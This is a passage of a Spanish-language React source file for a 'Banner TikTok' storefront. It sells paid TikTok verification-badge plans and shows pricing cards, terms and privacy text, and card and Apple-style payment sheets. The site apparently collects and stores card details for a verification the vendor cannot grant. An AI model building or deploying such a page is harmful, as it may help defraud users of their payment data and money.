                {legal === "details" ? "Detalles" : legal === "terms" ? "Condiciones" : "Privacidad"}
              </h2>
              <button type="button" onClick={() => setLegal(null)} aria-label="Cerrar"
                className="flex h-[30px] w-[30px] items-center justify-center rounded-full bg-[#f2f2f2] text-[#6b6b6b] active:bg-[#e6e6e6]">
                <X className="h-4 w-4" strokeWidth={2.6} />
              </button>
            </div>

            <div className="overflow-y-auto px-4 py-4">
              {legal === "details" && (
                <div className="space-y-4">
                  <div className="rounded-[12px] bg-[#f7f7f7] p-4">
                    <div className="flex items-center justify-between text-[15px] text-[#1a1a1a]">
                      <span>Plan {plan.name}</span>
                      <span className="tabular-nums">{price}</span>
                    </div>
                    <div className="mt-2 flex items-center justify-between text-[13.5px] text-[#6b6b6b]">
                      <span>Pago único</span>
                      <span className="tabular-nums">{plan.delivery}</span>
                    </div>
                  </div>

                  <div>
                    <p className="mb-2 text-[13px] font-medium uppercase tracking-[0.03em] text-[#8a8a8a]">Moneda</p>
                    <div className="grid grid-cols-2 gap-2">
                      {currencyOptions.map((cur) => {
                        const on = currency === cur;
                        return (
                          <button key={cur} type="button" onClick={() => setCurrency(cur)}
                            className={`flex h-[46px] items-center justify-center gap-2 rounded-[10px] text-[16px] ${on ? "border-[1.5px] border-[#5b4ce0] bg-[#5b4ce0]/8 text-[#1a1a1a]" : "bg-[#f4f4f4] text-[#1a1a1a]"}`}>
                            <span>{cur === "USD" ? "🇺🇸" : country.flag}</span>{cur}
                          </button>
                        );
                      })}
                    </div>
                  </div>

                  <div className="flex items-center gap-3 rounded-[12px] bg-[#f7f7f7] px-4 py-3">
                    <div className="min-w-0 flex-1">
                      <p className="text-[15px] text-[#1a1a1a]">Incluido en el plan</p>
                      <p className="mt-0.5 text-[13px] text-[#6b6b6b]">{plan.features.length} puntos · entrega en {plan.delivery}</p>
                    </div>
                    <BadgeCheck className={`h-6 w-6 shrink-0 ${plan.badge === "pill-gold" ? "text-[#c9a227]" : "text-[#0570de]"}`} strokeWidth={1.75} />
                  </div>

                  <p className="text-[13.5px] leading-relaxed text-[#6b6b6b]">
                    {country.currency === "USD"
                      ? "El cargo se hará en dólares estadounidenses."
                      : `1 USD ≈ ${country.rate.toLocaleString("es")} ${country.currency}. Los cargos pueden variar según los tipos de cambio del emisor.`}
                  </p>
                  <p className="text-[13.5px] leading-relaxed text-[#6b6b6b]">
                    Se hará un cargo único de {price} al confirmar. No hay renovación automática.
                  </p>
                </div>
              )}

              {(legal === "terms" || legal === "privacy") && (
                <div className="space-y-3.5 text-[14px] leading-[1.55] text-[#3f3f3f]">
                  <p className="text-[#8a8a8a]">Última actualización: {new Date().toLocaleDateString()}</p>
                  {legal === "terms" ? (
                    <>
                      <p>Al agregar una forma de pago autorizas a Banner TikTok a guardar los datos de la tarjeta para las compras que realices dentro del servicio.</p>
                      <p>El cargo se efectúa únicamente cuando confirmas la compra. El plan se cobra una sola vez y no se renueva automáticamente.</p>
                      <p>La entrega del servicio es digital y comienza dentro del plazo indicado en el plan contratado.</p>
                      <p>Si el cobro falla, se intentará con la siguiente forma de pago disponible en tu cuenta. Puedes actualizar o eliminar la tarjeta en cualquier momento.</p>
                      <p>Los reembolsos se evalúan caso por caso y se procesan al mismo medio de pago utilizado, en un plazo de hasta 10 días hábiles.</p>
                      <p>La verificación final la decide TikTok; el plan contratado cubre la preparación y el envío de la solicitud.</p>
                    </>
                  ) : (
                    <>
                      <p>Recopilamos los datos de la tarjeta y la dirección de facturación para procesar el cobro y validar la operación.</p>
                      <p>La dirección IP se usa para estimar la ubicación y ajustar la configuración regional de tu cuenta.</p>
                      <p>Los datos de la tarjeta se transmiten cifrados mediante TLS y no se almacenan en texto plano.</p>
                      <p>No vendemos tus datos. Solo se comparten con el procesador de pagos y el banco emisor para completar la transacción.</p>
                      <p>Puedes solicitar la eliminación de tus datos escribiendo al soporte.</p>
                    </>
                  )}
                </div>
              )}
            </div>

            <div className="border-t border-[#ececec] px-4 py-3">
              <button type="button" onClick={() => setLegal(null)}
                className="h-[46px] w-full rounded-[12px] bg-[#f2f2f2] text-[16px] font-semibold text-[#5b4ce0] active:bg-[#e6e6e6]">
                Listo
              </button>
            </div>
          </div>
        </div>
      )}

      {apple && (
        <AppleSheet
          plan={plan}
          price={price}
          username={username}
          delivery={plan.delivery}
          onClose={() => setApple(false)}
          onConfirm={confirmPay}
        />
      )}
    </div>
  );
}

export function PricingPlans({ profile, onPay, onIdentify }: { profile: TikTokProfile | null; onPay?: (plan: Plan) => void; onIdentify?: () => void }) {
  const [selected, setSelected] = useState<Plan | null>(null);
  const username = profile?.username ?? "";

  return (
    <div>
      <div className="grid items-stretch gap-5 lg:grid-cols-3">
        {plans.map((p, index) => (
          <article key={p.id} className={`group relative overflow-hidden rounded-[28px] border p-5 shadow-[var(--shadow-card)] ${p.popular ? "border-foreground/30 bg-secondary/45" : "border-border bg-card"}`}>
            <div aria-hidden="true" className="pointer-events-none absolute inset-x-10 top-0 h-px bg-gradient-to-r from-transparent via-foreground/40 to-transparent" />
            <div aria-hidden="true" className="pointer-events-none absolute -right-20 -top-24 h-48 w-48 rounded-full bg-foreground/[0.035] blur-3xl" />

            <div className="relative flex h-full flex-col">
              <div className="flex h-7 items-center justify-between gap-3">
                <span className="font-mono text-[11px] tracking-[0.18em] text-muted-foreground">0{index + 1} / 03</span>
                {p.popular ? (
                  <span className="inline-flex items-center gap-1.5 rounded-full bg-foreground px-3 py-1 text-[10px] font-semibold uppercase tracking-[0.08em] text-background">
                    <Sparkles className="h-3 w-3" strokeWidth={1.8} /> Más elegido
                  </span>
                ) : (
                  <span className="rounded-full border border-border px-3 py-1 text-[10px] font-medium uppercase tracking-[0.08em] text-muted-foreground">Pago único</span>
                )}
              </div>

              <div className="mt-5 flex items-start justify-between gap-4">
                <div className="min-w-0">
                  <h3 className="text-[27px] font-semibold leading-none tracking-[-0.035em]">{p.name}</h3>
                  <p className="mt-2 max-w-[15rem] text-[13px] leading-relaxed text-muted-foreground">{p.tagline}</p>
                </div>
                <span className="flex h-11 w-11 shrink-0 items-center justify-center rounded-2xl border border-border bg-background/50">
                  <BadgeCheck className={`h-5 w-5 ${p.badge === "pill-gold" ? "text-verified-gold" : "text-verified"}`} strokeWidth={1.5} />
                </span>
              </div>

              <div className="mt-5 flex items-center justify-between gap-4 rounded-2xl border border-border/80 bg-background/45 px-4 py-4">
                <div>
                  <p className="text-[10px] font-medium uppercase tracking-[0.14em] text-muted-foreground">Inversión</p>
                  <p className="mt-1 flex items-baseline gap-1.5">
                    <span className="text-[34px] font-semibold leading-none tracking-[-0.045em]">{p.price}</span>
                    <span className="text-[13px] font-medium text-muted-foreground">USD</span>
                  </p>
                </div>
                <div className="border-l border-border pl-4 text-right">
                  <Clock className="ml-auto h-4 w-4 text-muted-foreground" strokeWidth={1.6} />
                  <p className="mt-1.5 text-[10px] uppercase tracking-[0.1em] text-muted-foreground">Entrega</p>
                  <p className="mt-0.5 text-[12px] font-medium">{p.delivery}</p>
                </div>
              </div>

              {profile && <div className="mt-4"><ProfilePreview profile={profile} badge={p.badge} /></div>}

              <div className="mt-5 flex-1 border-t border-border pt-5">
                <p className="text-[10px] font-medium uppercase tracking-[0.16em] text-muted-foreground">Todo lo que incluye</p>
                <ul className="mt-4 space-y-3.5">
                  {p.features.map((f) => (
                    <li key={f.text} className="flex items-center gap-3 text-[13px] leading-snug">
                      <span className="flex h-7 w-7 shrink-0 items-center justify-center rounded-full border border-border bg-background/45">
                        <f.icon className="h-[13px] w-[13px]" strokeWidth={1.7} />
                      </span>
                      <span>{f.text}</span>
                    </li>
                  ))}
                </ul>
              </div>

              <button
                data-plan={p.id}
                onClick={() => { if (!profile) { onIdentify?.(); return; } onPay?.(p); setSelected(p); }}
                className="mt-6 flex h-[52px] w-full items-center justify-between rounded-full bg-foreground px-5 text-[15px] font-semibold text-background transition active:scale-[0.98]"
              >
                <span>{profile ? `Elegir ${p.name}` : "Vincular cuenta"}</span>
                <span className="flex items-center gap-2 text-[13px] font-medium">{profile ? `Pagar ${p.price} USD` : p.name} <CreditCard className="h-4 w-4" strokeWidth={1.7} /></span>
              </button>
            </div>
          </article>
        ))}
      </div>

      <p className="mt-6 px-2 text-center text-[12px] leading-relaxed text-muted-foreground">
        Al pagar aceptas los <Link to="/terminos" className="text-foreground underline underline-offset-2">Términos y condiciones</Link>. La verificación final la decide TikTok.
      </p>
      <p className="mt-2 flex items-center justify-center gap-1.5 text-[12px] text-muted-foreground">
        <Lock className="h-3 w-3" strokeWidth={2} /> Pago cifrado y seguro
      </p>

      {selected && profile && <PaymentSheet plan={selected} username={username} onClose={() => setSelected(null)} />}
    </div>
  );
}